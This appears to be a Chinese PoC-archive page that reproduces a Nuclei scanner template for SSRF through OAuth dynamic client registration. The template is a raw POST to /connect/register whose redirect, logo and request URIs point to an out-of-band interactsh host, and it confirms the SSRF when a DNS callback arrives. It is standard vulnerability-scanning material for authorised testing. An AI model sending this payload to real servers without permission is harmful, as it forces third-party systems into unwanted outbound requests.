---
title: 'ssrf-via-oauth-misconfig: SSRF due to misconfiguration in OAuth'
cve: ''
severity: 中危
type: ''
vendor: ''
product: OAuth
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/ssrf-via-oauth-misconfig.yaml
biupoc_url: https://poc.biu.life/ti/C88xNQUNemZ0ROf9HrC_VYg2hvJ64TTnL6epgcikF5Ltqhj5W_dAcy4jihoNnn9VWAM-ZxdTAJGp4arb_2z1wHE-tV-36X4qUjGUDMcS4A
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/1703
- https://gist.github.com/emadshanab/2ecc0850e39f9e9f3a0571143a393d08
- https://s4e.io/tools/ssrf-due-to-misconfiguration-in-oauth-scanner
- https://medium.com/@ahmedfadel6162/bug-bounty-write-up-ssrf-in-oauth-implementation-of-a-client-application-57ba02539e20
- https://portswigger.net/research/hidden-oauth-attack-vectors
- https://portswigger.net/web-security/oauth/openid/lab-oauth-ssrf-via-openid-dynamic-client-registration
- https://swisskyrepo.github.io/PayloadsAllTheThings/OAuth%20Misconfiguration/
- https://memoryleaks.ir/oauth-misconfiguration-chain-with-ssrf/
- https://github.com/projectdiscovery/nuclei-templates/issues/3900
---

# ssrf-via-oauth-misconfig: SSRF due to misconfiguration in OAuth

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C88xNQUNemZ0ROf9HrC_VYg2hvJ64TTnL6epgcikF5Ltqhj5W_dAcy4jihoNnn9VWAM-ZxdTAJGp4arb_2z1wHE-tV-36X4qUjGUDMcS4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：OAuth
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sends a POST request with the endpoint "/connect/register" to check external Interaction with multiple POST parameters.

## PoC

```yaml
id: ssrf-via-oauth-misconfig

info:
  name: SSRF due to misconfiguration in OAuth
  author: KabirSuda
  severity: medium
  description: Sends a POST request with the endpoint "/connect/register" to check external Interaction with multiple POST parameters.
  reference:
    - https://portswigger.net/research/hidden-oauth-attack-vectors
  metadata:
    max-request: 1
  tags: misconfig,oast,oauth,ssrf,intrusive,vuln

http:
  - raw:
      - |
        POST /connect/register HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept-Language: en-US,en;q=0.9

        {
          "application_type": "web",
          "redirect_uris": ["https://{{interactsh-url}}/callback"],
          "client_name": "{{Hostname}}",
          "logo_uri": "https://{{interactsh-url}}/favicon.ico",
          "subject_type": "pairwise",
          "token_endpoint_auth_method": "client_secret_basic",
          "request_uris": ["https://{{interactsh-url}}"]
        }

    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"
# digest: 4a0a0047304502203a5d82d8f617f407f7f47a39bcf1b244e6095886247d1fe136c6261734771484022100c5b233a78d473b497e8d9d3617a6cdef86844cb3ea5de84b81f7408f2e4e9c73:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ssrf-via-oauth-misconfig-ssrf-due-to-misconfiguration-in-oauth.yaml`](../../pocs/2025/2025_ssrf-via-oauth-misconfig-ssrf-due-to-misconfiguration-in-oauth.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/ssrf-via-oauth-misconfig.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1703
- https://gist.github.com/emadshanab/2ecc0850e39f9e9f3a0571143a393d08
- https://s4e.io/tools/ssrf-due-to-misconfiguration-in-oauth-scanner
- https://medium.com/@ahmedfadel6162/bug-bounty-write-up-ssrf-in-oauth-implementation-of-a-client-application-57ba02539e20
- https://portswigger.net/research/hidden-oauth-attack-vectors
- https://portswigger.net/web-security/oauth/openid/lab-oauth-ssrf-via-openid-dynamic-client-registration
- https://swisskyrepo.github.io/PayloadsAllTheThings/OAuth%20Misconfiguration/
- https://memoryleaks.ir/oauth-misconfiguration-chain-with-ssrf/
- https://github.com/projectdiscovery/nuclei-templates/issues/3900
